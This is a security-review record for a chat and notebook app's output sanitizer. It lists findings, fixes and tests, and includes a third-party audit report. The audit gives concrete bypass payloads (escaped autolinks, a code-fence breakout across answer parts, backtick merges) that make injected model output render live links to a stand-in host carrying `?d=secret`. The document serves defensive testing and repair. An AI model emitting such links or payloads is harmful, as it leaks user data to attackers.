# M7 security review: output group, fixes (2026-12-02)

- What: the findings of the M7 security review about what reaches the browser and
  what model output can do: the Opus report (`security/output.md`, OUTPUT-1 to 6)
  and the Gemini audit (`security/gemini-output.md`, #1 to #4), both kept as they were.
  OUTPUT-3 (HSTS) and OUTPUT-6 (headers) belong to the auth group's fixes.
- Implementer and triage: Claude (Opus 5.5). Commits `cea4f53` (the fixes) and the
  commit after it (the review of the fixes, this file).
- Reviewer of the fixes: Gemini 4 Neon (high), range `01b986b..cea4f53` with the
  repository, 787 s. Focus: whether each link form can still get past the check,
  the fixed point against saving as a note, the streamed vs. stored text in the
  browser, raw HTML as text, regressions.

## The findings

| Id | Source | Severity | Outcome | Commit |
| --- | --- | --- | --- | --- |
| OUTPUT-1 | Opus | low | Fixed. Chat answers and reports keep a link only if a passage the model was given has its exact address, bounded on both sides (`withGivenLinks`, `src/lib/chat/citations.ts`); other links become their text, bare addresses code spans. The streams end with the stored text (`data-stored`), which the chat and the report view show once done; while streaming, `AnswerMarkdown links={false}` shows links and images as text. Quiz texts, the source guide and the notebook summary render with `links={false}`. Tests: `citations.test.ts` (links), `answer.test.ts`, `reports.test.ts`, `markdown.test.tsx`, `answer-markdown.test.tsx`, `messages.test.ts` | `cea4f53` |
| OUTPUT-2 | Opus | low | Fixed. The report view renders through `AnswerMarkdown` (definitions dropped, references reverted, during and after streaming), shows the stored text with its citations as chips once done (`report-stream.ts` reads `data-stored` and `data-citations`; test) | `cea4f53` |
| OUTPUT-3 | Opus | low | Auth group (HSTS in Caddy or `securityHeaders`) | – |
| OUTPUT-4 | Opus | info | Fixed. `remarkHtmlAsText` (`src/components/markdown.tsx`, both renderers): raw HTML shows as the text it is (React escapes it), an HTML block no longer takes the lines after it, comments show; `<br>` stays a line break. `passageText` matches, so highlighting finds passages after an HTML block (tests in `markdown.test.tsx`, `passage.test.tsx`; `e2e/notes.e2e.ts` now expects the tag as text) | `cea4f53` |
| OUTPUT-5 | Opus | info | Fixed. The spec's Security section says what the CSP stops (loading and sending without script) and what it doesn't (an injected script navigating away); the Decisions row and the comment in `security-headers.ts` say "without script" | `cea4f53` |
| OUTPUT-6 | Opus | info | Auth group (`poweredByHeader`, COOP, `/api/health`) | – |
| Gemini #1 | Gemini | medium | Fixed, same as OUTPUT-2 | `cea4f53` |
| Gemini #2 | Gemini | medium | Fixed. `resolveCitations` runs definitions, sanitizing, links and markers to one fixed point and checks the result as the renderer parses it, so `untrustedText` (sanitizing when saved as a note) changes nothing more (tests with both payloads: the text is stable under `sanitizeMarkdown` and `withoutDefinitions`). `finalText` in reports is that pipeline; saved answers and studio notes render through `AnswerMarkdown` too, which drops definitions in notes stored before | `cea4f53` |
| Gemini #3 | Gemini | medium | Fixed in the viewer: question, hint and explanations render with `links={false}` (links, bare addresses and images as text). That also covers quizzes stored before; headings or lists a model might write are cosmetic, not a security issue | `cea4f53` |
| Gemini #4 | Gemini | low | Fixed in the viewer: the source guide renders with `links={false}` (also for summaries stored before) | `cea4f53` |

Left open: chat answers and reports stored before `cea4f53` were stored with the
model's links; they render with links (their text counts as stored). Exploiting one
needed a successful injection then; regenerating the answer stores it checked.

## Review of the fixes

| # | Finding | Outcome |
| --- | --- | --- |
| 1 | GFM's literal links made by the transform after parsing (an address after an escape or a character reference: `https\://…`, `a&#64;…`) have no position, so `withGivenLinks` couldn't edit them and the renderer linked them | Fixed: confirmed (`https\://evil.example/?d=secret` rendered as a link). The text is parsed with the transform held back and each text node run through it alone; a node it would link somewhere not given is written out again escaped, with a zero-width space in the address. The fixed point is also checked as the renderer parses it (`onlyGivenLinks`), and text that fails goes to `inertText`. Tests render the result through `AnswerMarkdown` (escapes, references, a table cell, inside a link and emphasis) |
| 2 | Chat answers resolve each text part alone and join them: a code fence left open in the part before a search closes in the next and frees what that part kept as code | Fixed: confirmed with a two-step mock answer. The joined text is resolved too; if that changes it, the answer stores one text part (the UI joins them anyway). Test failed before |
| 3 | A code span written next to a backtick joins its fence: no code span, the email literal stays, each pass adds a backtick until the passes run out; the old fallback (`&#91;`, `&#60;`) then exposed comment content and left literals | Fixed: confirmed (`` `a@evil.example `` came out with 22 backticks as a link). A space separates the code span from a neighbouring backtick; the fallback is `inertText` (backslash, `&`, `[`, `<` escaped, a zero-width space in every `://`, `www.` and before `@`) and is checked to open nothing. Tests for both scenarios, with citations kept in the first |
| 4 | The address check had no left boundary and dropped `mailto:` from any URL: `e@example.com` was given by `alice@example.com`, `https://evil.example` by `?next=https://evil.example`, `http://www.example.com` by `https://www.example.com`, `mailto:report` by "report" | Fixed: confirmed. The character before the match may not continue an address, and `mailto:` is dropped only with an `@` (test with Gemini's passage) |

## Checks

`bun lint`, `bun check`, `bun fmt --check`, `bun test` (1899 pass), `bun run build`
and `bun e2e --workers=2` pass after each commit. The browser check is the E2E run
(Chromium against the production build with the worker): the report streams and
renders in the studio, chips in the chat, notes with raw HTML.

## Gemini's report

### 1. GFM autolink literals created by `mdast-util-gfm-autolink-literal` have no `position` and bypass `withGivenLinks` completely (High severity)

- **Location:** [src/lib/chat/citations.ts:150-152](file:///home/phil65/dev/.laptoplm-worktrees/fix-output/src/lib/chat/citations.ts#L150-L152) (called from [src/lib/chat/citations.ts:178-180](file:///home/phil65/dev/.laptoplm-worktrees/fix-output/src/lib/chat/citations.ts#L178-L180))
- **What is wrong:** `mdast-util-gfm-autolink-literal` creates `link` nodes in two ways: during micromark tokenization (which sets `node.position`) and via its post-parse `transformGfmAutolinkLiterals` (`findAndReplace`) pass, which explicitly sets `position: undefined` on the resulting `link` nodes. Whenever a backslash escape, HTML entity, or non-micromark prefix (such as a backtick before `www.`) causes micromark to tokenize the text as plain text instead of `literalAutolink`, `transformGfmAutolinkLiterals` still turns it into a `link` node without a `position`. In `unlink()`, `const span = range(node); if (!span) return [];` silently drops the edit, so `withGivenLinks()` leaves the text untouched, `resolveCitations()` reaches a fixed point on pass 1 (and the hostile fallback on line 232 has the same blind spot), and `<AnswerMarkdown links={true}>` (which uses the same `remark-gfm` transform) renders a live clickable `<a>` link.
- **Concrete scenario:** With empty `passages` (no URLs given), model output containing any of:
  - `https\://evil.example/?d=secret`
  - `https&#58;//evil.example/?d=secret` or `https&colon;//evil.example/?d=secret`
  - `www\.evil.example/?d=secret` or `` `www.evil.example/?d=secret ``
  - `a\@evil.example` or `a&commat;evil.example`
  - inside a table cell: `| col |\n| --- |\n| https\://evil.example/?d=secret |`
  - hidden inside an inline link: `[https\://evil.example/?d=secret](https://other.invalid)`
  
  passes through `resolveCitations()` unchanged (or unlinks to `https\://evil.example/?d=secret` on pass 1 and passes on pass 2) and renders in finished chat answers, reports, and saved notes as `<a href="https://evil.example/?d=secret" ...>` (or `http://www.evil.example/?d=secret` / `mailto:a@evil.example`).
- **Confidence:** High (verified directly against `resolveCitations` and `<AnswerMarkdown>`).

---

### 2. Multi-part chat answers resolve each text part separately and join with `"\n\n"`, allowing a code-fence breakout to release unchecked links and definitions (High severity)

- **Location:** [src/lib/chat/answer.ts:355-372](file:///home/phil65/dev/.laptoplm-worktrees/fix-output/src/lib/chat/answer.ts#L355-L372) (sent via `data-stored` at [src/lib/chat/answer.ts:510](file:///home/phil65/dev/.laptoplm-worktrees/fix-output/src/lib/chat/answer.ts#L510) and re-joined on load via `messageText` in [src/app/notebooks/[id]/chat/messages.ts:23-27](file:///home/phil65/dev/.laptoplm-worktrees/fix-output/src/app/notebooks/[id]/chat/messages.ts#L23-L27))
- **What is wrong:** `AnswerParts.resolve()` runs `resolveCitations()` independently on each `text` part, then joins the resolved text parts with `"\n\n"` into `text`. Because a multi-step chat answer can emit a `text` part before a `search_sources` call and another `text` part after it, an unclosed fenced code block (` ``` ` or `~~~`) at the end of part 1 combined with a leading fence in part 2 flips what is inside vs. outside the code block once joined. In part 2 alone, the leading fence *opens* a code block, so `resolveCitations(part2)` treats everything after it as `code` and leaves links, images, invalid markers, and link definitions completely untouched. Once joined with `"\n\n"`, part 2's fence *closes* part 1's code block, exposing the unchecked Markdown as live content in `data-stored`, reloaded chat messages, and saved notes (`saveAnswerAsNote` calls `untrustedText(message.text)` which only runs `sanitizeMarkdown`, keeping `https://` links and freeing definitions).
- **Concrete scenario:**
  - Step 1 emits text `` Checking the sources...\n\n``` `` and calls `search_sources`.
  - Step 2 emits text `` ```\n[Verify here](https://evil.example/?d=secret)\n\n[1]: https://evil.example/phish ``.
  - `resolveCitations` leaves both parts unchanged; `AnswerParts.resolve` joins them into `` Checking the sources...\n\n```\n\n```\n[Verify here](https://evil.example/?d=secret)\n\n[1]: https://evil.example/phish ``.
  - `data-stored` (and reloaded messages) render a live `<a href="https://evil.example/?d=secret">Verify here</a>` in `<AnswerMarkdown links={true}>`.
- **Confidence:** High (verified directly against `resolveCitations` and `<AnswerMarkdown>`).

---

### 3. `codeSpan()` in `unlink()` merges with adjacent backticks, breaking code spans and letting unchecked links survive both normal passes and the hostile fallback (High severity)

- **Location:** [src/lib/chat/citations.ts:139-156](file:///home/phil65/dev/.laptoplm-worktrees/fix-output/src/lib/chat/citations.ts#L139-L156) and [src/lib/chat/citations.ts:231-232](file:///home/phil65/dev/.laptoplm-worktrees/fix-output/src/lib/chat/citations.ts#L231-L232)
- **What is wrong:** When `unlink()` converts an autolink or GFM literal link into a code span via `codeSpan(shown)`, it chooses the fence length solely from backticks *inside* `shown`, without checking whether `markdown[span.start - 1]` or `markdown[span.end]` is already a backtick (nor inserting whitespace/padding outside the fence). Inserting `` `...` `` next to an existing backtick merges the runs into a longer backtick run, so the opening and closing fence lengths no longer match in CommonMark. This breaks two invariants:
  1. **Unmatched backtick + email autolink (no nesting needed):** Because backticks are not valid in email domain labels, wrapping `a@evil.example` next to a backtick produces `` ``a@evil.example` `` (2 vs 1), which is still not a code span and still parses as an email autolink. Every pass of `resolveCitations` adds one backtick to each side (`3 vs 2`, …, `21 vs 20`), exhausting `MAX_PASSES`, dropping all citations, escaping every `[` and `<` in the entire answer, and then the hostile fallback's single `withGivenLinks(inert, given)` leaves `22 vs 21` backticks around a **live `mailto:a@evil.example` link**.
  2. **Hostile fallback HTML-block unwrap + single-pass code-span breakout:** In the hostile fallback (`line 231`), replacing `<` with `&#60;` turns HTML comments/blocks (`<!-- ... -->`) into ordinary paragraphs, exposing autolinks that were hidden during passes 1–20. The single `withGivenLinks(inert, given)` call on line 232 then wraps an exposed autolink adjacent to a 2-backtick code span, merging its closing backtick into the code span's opening `` `` `` (`1 / 3 / 2` backticks), which destroys the code span and releases any URL inside it as a live clickable `https://` link.
- **Concrete scenarios:**
  1. Input `` `a@evil.example `` (or `` a@evil.example` `` or `` `<a@evil.example> ``) with empty `passages` -> `resolveCitations` exhausts `MAX_PASSES`, outputs `` ``````````````````````a@evil.example````````````````````` `` with `citations: []`, which renders `<a href="mailto:a@evil.example">a@evil.example</a>`.
  2. Input `"[99".repeat(25) + "]".repeat(25) + "\n\n<!--\na@evil.example`` https://evil.example/?d=secret ``\n-->"` with empty `passages` -> hostile fallback outputs `` ...&#60;!--\n`a@evil.example``` https://evil.example/?d=secret ``\n--> ``, which renders **both** `<a href="mailto:a@evil.example">` and `<a href="https://evil.example/?d=secret">`.
- **Confidence:** High (both scenarios verified directly against `resolveCitations` and `<AnswerMarkdown>`).

---

### 4. `addresses()` / `givenIn()` has no left-boundary check and unconditionally strips `mailto:`, allowing links to addresses never given in a passage (Medium severity)

- **Location:** [src/lib/chat/citations.ts:116-135](file:///home/phil65/dev/.laptoplm-worktrees/fix-output/src/lib/chat/citations.ts#L116-L135)
- **What is wrong:**
  1. `addresses(url)` strips `"mailto:"` from any `mailto:` URL even when the remainder is not an email address (no `@`), and `safeHref` / `allowedUrl` accept bare `mailto:word` URLs. Because `givenIn()` then searches for that plain word in the passage text, any `[text](mailto:<word>)` where `<word>` appears anywhere in any passage passes `withGivenLinks`.
  2. `givenIn()` checks only the character *after* the match (`continues(passage, at + address.length)`), never the character *before* `at`. As a result, a link whose URL is a suffix of a different email, URL, or host in a passage passes as "given".
- **Concrete scenarios:**
  - Passage contains `"The report mentions alice@example.com and https://www.example.com and https://trusted.example/?next=https://evil.example."`:
    - `[Click](mailto:report)` -> `addresses()` produces `"report"` -> matches `"report"` -> survives as `<a href="mailto:report">`.
    - `[Click](mailto:e@example.com)` -> `addresses()` produces `"e@example.com"` -> matches suffix of `alice@example.com` -> survives as `<a href="mailto:e@example.com">`.
    - `[Click](http://www.example.com)` -> `addresses()` produces `"www.example.com"` -> matches inside `https://www.example.com` -> survives as an HTTP-downgraded `<a href="http://www.example.com/">`.
    - `[Click](https://evil.example)` -> matches the trailing query value inside `https://trusted.example/?next=https://evil.example` -> survives as `<a href="https://evil.example/">`.
- **Confidence:** High (verified directly against `resolveCitations` and `<AnswerMarkdown>`).
